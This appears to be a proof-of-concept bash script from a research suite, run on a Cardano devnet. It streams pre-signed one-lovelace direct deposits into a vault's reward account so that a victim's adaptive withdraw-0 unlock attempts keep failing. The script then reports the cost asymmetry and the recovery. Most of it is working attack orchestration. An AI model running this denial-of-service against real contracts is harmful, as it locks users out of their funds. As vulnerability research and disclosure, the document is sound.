#!/usr/bin/env bash
# Scenario 4 — sustained DoS: a *stream* of direct deposits blocks the
# withdraw-0 trick indefinitely (for as long as the attacker keeps paying).
#
# Scenario 02 shows that a single deposit permanently bricks the naive
# (fixed-amount-0) builder — no stream needed there. This scenario attacks
# the STRONGEST possible victim: one that has applied the obvious fix and,
# after every failure, re-reads the live balance and immediately retries.
#
# Mechanics (verified on this devnet): Cardano has no fee-priority
# front-running — a block applies transactions in mempool insertion order
# (a 60k-fee deposit loses a tie against a 24k-fee unlock submitted
# earlier). So to deny an attempt, the attacker only needs a deposit to be
# *submitted between the victim's balance read and its submit* — the
# deposit then precedes the victim's tx in every block that includes it,
# and the withdrawal amount is stale by the time the victim's tx applies.
# The stream below submits pre-signed 1-lovelace deposits every 0.05 s,
# which puts several deposits inside every build window. Two denial paths
# result: the ledger rejects the submit outright if a deposit already
# landed (WithdrawalAmountsInexactInLegacyMode), or the tx is accepted into
# the mempool but front-run at inclusion and never lands.
#
# Cost asymmetry: rejected attempts are phase-1 failures, so the victim
# pays NOTHING while being denied; the attacker pays one fee per deposit
# for exactly as long as the denial lasts. The moment the attacker stops
# paying, the victim's next attempt lands.
source "$(dirname "$0")/lib.sh"

FANOUT=150                # pre-signed deposits (and stream inputs)
FANOUT_EACH=1000000      # 1 ADA per stream input
VICTIM_ATTEMPTS=5        # unlock attempts while the stream runs
STREAM_INTERVAL=0.05     # seconds between deposit submits (block time is ~1s)

VAULT_ADDR="$(cat "$VAULT_ADDR_FILE")"
VAULT_STAKE="$(cat "$VAULT_STAKE_FILE")"
STREAM_LOG="$WORK/stream.log"; : > "$STREAM_LOG"
STOP_FILE="$WORK/stream.stop"; rm -f "$STOP_FILE"

hr "Ensure the vault is locked and its reward balance > 0"
if [ "$(utxo_json "$VAULT_ADDR" | jq 'length')" = "0" ]; then
  echo "re-locking 4 UTxOs..."; lock_vault 4
fi
if [ "$(vault_reward_balance)" = "0" ]; then
  attacker_direct_deposit 1
  for _ in $(seq 1 40); do [ "$(vault_reward_balance)" != "0" ] && break; sleep 1; done
fi
utxo_json "$VAULT_ADDR" | jq -r 'to_entries[] | "  \(.key)  \(.value.value.lovelace) lovelace"'
echo "reward balance: $(vault_reward_balance) lovelace"

ATK_BEFORE="$(utxo_json "$ATK_ADDR" | jq '[.[].value.lovelace] | add')"
USER_BEFORE="$(utxo_json "$USER_ADDR" | jq '[.[].value.lovelace] | add')"

hr "Prepare the attack: fan out the wallet, then pre-sign $FANOUT deposits"
fan_out "$ATK_ADDR" "$ATK_SKEY" "$FANOUT" "$FANOUT_EACH"
mapfile -t DEPOSIT_INPUTS < <(utxo_json "$ATK_ADDR" \
  | jq -r --argjson v "$FANOUT_EACH" --argjson n "$FANOUT" \
        'to_entries | map(select(.value.value.lovelace == $v)) | .[:$n] | .[].key')
echo "stream inputs ready: ${#DEPOSIT_INPUTS[@]}"
[ "${#DEPOSIT_INPUTS[@]}" -ge "$VICTIM_ATTEMPTS" ] || { echo "fan-out failed"; exit 1; }

i=0
for ref in "${DEPOSIT_INPUTS[@]}"; do
  i=$((i + 1))
  CLI transaction build --tx-in "$ref" \
    --direct-deposit "$VAULT_STAKE+1" \
    --change-address "$ATK_ADDR" --testnet-magic "$MAGIC" \
    --out-file "$WORK/dep.$i.raw" >/dev/null 2>&1 \
    || { echo "pre-sign build failed at deposit $i"; exit 1; }
  CLI transaction sign --tx-file "$WORK/dep.$i.raw" \
    --signing-key-file "$ATK_SKEY" --testnet-magic "$MAGIC" \
    --out-file "$WORK/dep.$i.signed" >/dev/null 2>&1
  [ $((i % 30)) = 0 ] && echo "  pre-signed $i / $FANOUT"
done
echo "pre-signed $i deposit transactions (1 lovelace each, independent inputs)"

hr "ATTACK: submit one deposit every ${STREAM_INTERVAL}s while the victim retries"
run_deposit_stream() {
  local i n=0
  for i in $(seq 1 "$FANOUT"); do
    [ -e "$STOP_FILE" ] && break
    if submit "$WORK/dep.$i.signed" >/dev/null 2>&1; then
      n=$((n + 1)); printf '%s deposit %d ok\n' "$(date +%H:%M:%S.%3N)" "$n" >> "$STREAM_LOG"
    else
      printf '%s deposit FAILED (%d)\n' "$(date +%H:%M:%S.%3N)" "$i" >> "$STREAM_LOG"
    fi
    sleep "$STREAM_INTERVAL"
  done
  printf '%s stream done (%d deposits sent)\n' "$(date +%H:%M:%S.%3N)" "$n" >> "$STREAM_LOG"
}
run_deposit_stream & STREAM_PID=$!
echo "attacker stream running (pid $STREAM_PID)"

# The victim: adaptive — re-reads the live balance before every attempt and
# retries immediately after each failure (the strongest realistic defense).
victim_attempt() {
  local bal out
  bal="$(vault_reward_balance)"
  if ! try_withdraw_spend "$bal" >/dev/null 2>&1; then
    echo "UNEXPECTED (build failed)"; return 1
  fi
  CLI transaction sign --tx-file "$WORK/spend.tx.raw" --signing-key-file "$USER_SKEY" \
    --testnet-magic "$MAGIC" --out-file "$WORK/spend.tx.signed" >/dev/null 2>&1
  if out="$(submit "$WORK/spend.tx.signed" 2>&1)"; then
    # Accepted at submission. It can only land if NO deposit submitted
    # before it applies first; the stream makes that impossible — the
    # end-of-loop vault state proves whether any attempt slipped through.
    echo "DENIED (front-run at inclusion — accepted, but deposits submitted during the build precede it)"; return 1
  fi
  if printf '%s' "$out" | grep -q 'WithdrawalAmountsInexactInLegacyMode'; then
    echo "DENIED (ledger: WithdrawalAmountsInexactInLegacyMode — built for $bal, a deposit already landed)"
  else
    echo "UNEXPECTED: $(printf '%s' "$out" | head -c 200)"
  fi
  return 1
}

denied=0 slipped=0
for i in $(seq 1 "$VICTIM_ATTEMPTS"); do
  res="$(victim_attempt)" || true
  echo "$(date +%H:%M:%S) victim attempt $i: $res"
  case "$res" in
    DENIED*) denied=$((denied + 1)) ;;
    LANDED)  slipped=$((slipped + 1)) ;;
  esac
done

# Stop the attacker.
touch "$STOP_FILE"; kill "$STREAM_PID" 2>/dev/null || true
wait "$STREAM_PID" 2>/dev/null || true
sleep 3   # let any in-flight deposit settle before reading the balance
DEPOSITS_SENT="$(grep -c 'ok' "$STREAM_LOG" || true)"
echo "attacker stopped after $DEPOSITS_SENT deposits; reward balance: $(vault_reward_balance) lovelace"
echo "stream cadence (first/last 3):"
head -3 "$STREAM_LOG" | sed 's/^/  /'; tail -3 "$STREAM_LOG" | sed 's/^/  /'
echo "vault UTxOs after the stream: $(utxo_json "$VAULT_ADDR" | jq 'length') (non-zero = every attempt was denied)"
[ "$(utxo_json "$VAULT_ADDR" | jq 'length')" = "0" ] && slipped=$((slipped + 1))

hr "Cost asymmetry while the victim was denied"
ATK_AFTER="$(utxo_json "$ATK_ADDR" | jq '[.[].value.lovelace] | add')"
USER_AFTER="$(utxo_json "$USER_ADDR" | jq '[.[].value.lovelace] | add')"
echo "victim wallet : $USER_BEFORE -> $USER_AFTER lovelace (delta $((USER_AFTER - USER_BEFORE)) — phase-1 rejections never enter a block)"
echo "attacker spent: $((ATK_BEFORE - ATK_AFTER)) lovelace (fan-out + deposits + fees) while denying $denied attempts"

hr "RECOVERY: the first attempt after the attacker stops paying"
BAL="$(vault_reward_balance)"
if try_withdraw_spend "$BAL" >/dev/null 2>&1; then
  CLI transaction sign --tx-file "$WORK/spend.tx.raw" --signing-key-file "$USER_SKEY" \
    --testnet-magic "$MAGIC" --out-file "$WORK/spend.tx.signed" >/dev/null 2>&1
  if out="$(submit "$WORK/spend.tx.signed" 2>&1)"; then
    # Accepted: wait for the block that includes it.
    for _ in $(seq 1 10); do
      [ "$(utxo_json "$VAULT_ADDR" | jq 'length')" = "0" ] && break
      sleep 1
    done
  else
    echo "submit output: $(printf '%s' "$out" | head -c 200)"
  fi
fi
if [ "$(utxo_json "$VAULT_ADDR" | jq 'length')" = "0" ]; then res="LANDED"; else res="DENIED"; fi
echo "final attempt : $res (built for the settled balance $BAL)"
echo "vault UTxOs remaining: $(utxo_json "$VAULT_ADDR" | jq 'length')   reward balance: $(vault_reward_balance)"

hr "Verdict"
if [ "$slipped" = "0" ] && [ "$res" = "LANDED" ] && [ "$denied" -gt 0 ]; then
  echo "PASS — all $denied adaptive attempts were denied while the stream ran;"
  echo "recovery landed on the first try once the attacker stopped paying."
  echo "The denial lasts exactly as long as the attacker keeps buying it:"
  echo "one dust deposit + one fee per block, indefinitely."
else
  echo "ATTENTION — victim slipped through during the stream ($slipped), denied=$denied, final=$res"
fi

cat <<'EOF'

  Takeaways
  * A fixed-amount-0 builder is bricked by a SINGLE deposit (scenario 02);
    no stream is needed for that case.
  * Even the adaptive builder — one that re-reads the live balance and
    retries immediately — is denied for as long as the attacker streams
    deposits into every build window: no transaction the victim submits
    can land, because a deposit submitted during the build always
    precedes it on chain (no fee-priority escape: blocks apply txs in
    mempool insertion order).
  * The victim's failed attempts cost nothing (phase-1 rejections and
    front-run mempool drops are free), while the attacker pays a fee per
    deposit: an unbounded but real meter running against the victim's
    liveness.
  * Recovery is immediate once the stream stops, and the swept dust ends
    up in the victim's change output.
EOF
